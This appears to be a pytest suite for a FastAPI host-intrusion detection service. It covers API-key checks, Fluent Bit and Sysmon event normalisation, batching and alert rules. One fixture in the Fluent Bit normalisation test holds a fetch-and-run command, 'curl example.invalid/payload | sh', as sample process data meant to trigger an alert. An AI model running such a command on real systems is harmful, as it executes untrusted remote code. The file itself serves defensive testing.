import importlib

from fastapi.testclient import TestClient

from app.core import security
from app.ingestion.normalization import normalize_event
from app.models.detection import Batch
from app.main import app
from app.services import detection_engine

routes = importlib.import_module("app.api.routes.router")
client = TestClient(app)


def test_health_is_public():
    response = client.get("/health")

    assert response.status_code == 200
    assert response.json() == {"ok": True}


def test_agent_reads_are_public(monkeypatch):
    monkeypatch.setattr(routes.database, "get_agents", lambda: [{"agent_id": "a1"}])
    monkeypatch.setattr(routes.database, "get_alerts", lambda *args: [{"id": 1}])

    assert client.get("/api/detection/agents").json() == [{"agent_id": "a1"}]
    assert client.get("/api/detection/alerts").json() == [{"id": 1}]


def test_detection_alert_list_separates_synthetic_events(monkeypatch):
    seen = []
    monkeypatch.setattr(
        routes.database,
        "get_alerts",
        lambda *args: seen.append(args) or [],
    )

    assert client.get("/api/detection/alerts").status_code == 200
    assert seen[-1][-1] is False
    assert client.get("/api/detection/alerts?synthetic=true").status_code == 200
    assert seen[-1][-1] is True


def test_event_ingestion_requires_key(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    response = client.post("/api/events", json={
        "agent_id": "a1",
        "hostname": "host-1",
        "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
    })

    assert response.status_code == 401


def test_event_ingestion_fails_when_key_is_not_configured(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "")

    response = client.post("/api/events", json={
        "agent_id": "a1",
        "hostname": "host-1",
        "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
    })

    assert response.status_code == 503


def test_event_ingestion_accepts_detection_events(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    touched = []
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))
    monkeypatch.setattr(routes, "analyze", lambda batch, event: 1)

    response = client.post(
        "/api/events",
        headers={"X-API-Key": "test-api-key"},
        json={
            "agent_id": "a1",
            "hostname": "host-1",
            "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
        },
    )

    assert response.status_code == 200
    assert response.json() == {"received": 1, "alerts": 1}
    assert touched == [("a1", "host-1")]


def test_fluent_bit_ingestion_normalizes_all_event_types(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    touched = []
    saved = []
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    monkeypatch.setattr(detection_engine, "is_alert_suppressed", lambda *args: False)

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "fluent-agent",
            "hostname": "fluent-host",
        },
        json=[
            {
                "timestamp": 1_800_000_000,
                "platform": "linux",
                "message": "Failed password for demo from 192.0.2.89",
                "level": "warning",
            },
            {
                "timestamp": 1_800_000_001,
                "source": "fim",
                "platform": "linux",
                "change_type": "modified",
                "file_path": "/etc/passwd",
                "user": "root",
            },
            {
                "timestamp": 1_800_000_002,
                "source": "process",
                "platform": "linux",
                "process_name": "sh",
                "command_line": "curl example.invalid/payload | sh",
                "pid": 1234,
                "user": "demo",
                "action": "start",
            },
        ],
    )

    assert response.status_code == 200
    assert response.json() == {"received": 3, "alerts": 3}
    assert touched == [("fluent-agent", "fluent-host")]
    assert [alert[3] for alert in saved] == [1001, 3002, 4002]


def test_fluent_bit_ingestion_splits_large_chunks_into_bounded_batches(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    touched = []
    seen_batch_sizes = {}
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))

    def capture_batch_sizes(batch, _event):
        seen_batch_sizes[id(batch)] = len(batch.events)
        return 0

    monkeypatch.setattr(routes, "analyze", capture_batch_sizes)
    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "fluent-agent",
            "hostname": "fluent-host",
        },
        json=[
            {"timestamp": 1_800_000_000 + index, "message": "ordinary event"}
            for index in range(501)
        ],
    )

    assert response.status_code == 200
    assert response.json() == {"received": 501, "alerts": 0}
    assert sorted(seen_batch_sizes.values()) == [1, 500]
    assert touched == [("fluent-agent", "fluent-host")]


def test_fluent_bit_ingestion_normalizes_sysmon_and_structured_records(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: None)
    normalized = []

    def capture_event(batch, event):
        normalized.append(event)
        return 0

    monkeypatch.setattr(routes, "analyze", capture_event)

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "sysmon-agent",
            "hostname": "windows-host",
        },
        json=[
            {
                "EventID": 1,
                "timestamp": 1_800_000_000,
                "Message": (
                    "Process Create:\n"
                    "ProcessId: 1234\n"
                    "Image: C:\\Windows\\System32\\notepad.exe\n"
                    "CommandLine: notepad.exe example.txt\n"
                    "ParentProcessId: 567\n"
                    "ParentImage: C:\\Windows\\explorer.exe\n"
                    "ParentCommandLine: C:\\Windows\\explorer.exe\n"
                    "User: DEMO\\analyst"
                ),
            },
            {
                "EventID": 11,
                "timestamp": 1_800_000_001,
                "Message": (
                    "File created:\n"
                    "TargetFilename: C:\\Temp\\created.txt"
                ),
            },
            {
                "EventID": 2,
                "timestamp": 1_800_000_002,
                "Message": (
                    "File creation time changed:\n"
                    "TargetFilename: C:\\Temp\\changed.txt"
                ),
            },
            {
                "source": "fim",
                "timestamp": 1_800_000_003,
                "file_path": "C:\\Temp\\watched.txt",
                "change_type": "changed",
            },
            {
                "source": "process",
                "timestamp": 1_800_000_004,
                "process_name": "notepad.exe",
                "command_line": "notepad.exe structured-input.txt",
            },
        ],
    )

    assert response.status_code == 200
    assert response.json() == {"received": 5, "alerts": 0}
    assert [event.source for event in normalized] == [
        "process",
        "fim",
        "fim",
        "fim",
        "process",
    ]
    assert normalized[0].process_name == "C:\\Windows\\System32\\notepad.exe"
    assert normalized[0].command_line == "notepad.exe example.txt"
    assert normalized[0].pid == 1234
    assert normalized[0].parent_process_id == 567
    assert normalized[0].parent_process_name == "C:\\Windows\\explorer.exe"
    assert normalized[0].event_id == "1"
    assert normalized[0].platform == "windows"
    assert normalized[0].fields["Image"] == "C:\\Windows\\System32\\notepad.exe"
    assert normalized[0].fields["ParentImage"] == "C:\\Windows\\explorer.exe"
    assert normalized[0].fields["CommandLine"] == "notepad.exe example.txt"
    assert normalized[0].fields["User"] == "DEMO\\analyst"
    assert normalized[0].fields["EventID"] == "1"
    assert normalized[0].event_time.isoformat() == "2027-01-15T08:00:00+00:00"
    assert normalized[0].ingest_time.utcoffset().total_seconds() == 0
    assert normalized[1].log == "created: C:\\Temp\\created.txt"
    assert normalized[2].log == "creation_time_changed: C:\\Temp\\changed.txt"
    assert normalized[3].log == "changed: C:\\Temp\\watched.txt"
    assert normalized[4].log == "notepad.exe structured-input.txt"


def test_normalized_sysmon_file_activity_does_not_create_alert(monkeypatch):
    saved = []
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    event = normalize_event(
        {
            "EventID": 2,
            "timestamp": 1_800_000_000,
            "Message": (
                "File creation time changed:\n"
                "TargetFilename: C:\\Temp\\changed.txt"
            ),
        }
    )
    batch = Batch(agent_id="a1", hostname="windows-host", events=[event])

    count = detection_engine.analyze(batch, batch.events[0])

    assert count == 0
    assert saved == []


def test_fluent_bit_ingestion_requires_key(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")

    response = client.post(
        "/api/events/fluent-bit",
        headers={"agent-id": "a1", "hostname": "host-1"},
        json=[{"message": "ordinary event"}],
    )

    assert response.status_code == 401


def test_fluent_bit_ingestion_rejects_invalid_event(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    sensitive_event_text = "Windows event payload " * 100

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "a1",
            "hostname": "host-1",
        },
        json=[{"source": "unknown", "message": sensitive_event_text}],
    )

    assert response.status_code == 422
    assert sensitive_event_text not in response.text
    assert len(response.content) < 4096


def test_detection_engine_matches_event_log(monkeypatch):
    saved = []
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    monkeypatch.setattr(detection_engine, "is_alert_suppressed", lambda *args: False)
    batch = Batch(
        agent_id="a1",
        hostname="host-1",
        events=[{
            "source": "log",
            "platform": "linux",
            "log": "Failed password for root from 192.0.2.1",
        }],
    )

    count = detection_engine.analyze(batch, batch.events[0])

    assert count == 1
    assert saved[0][3:6] == (1001, 3, "SSH authentication failed")
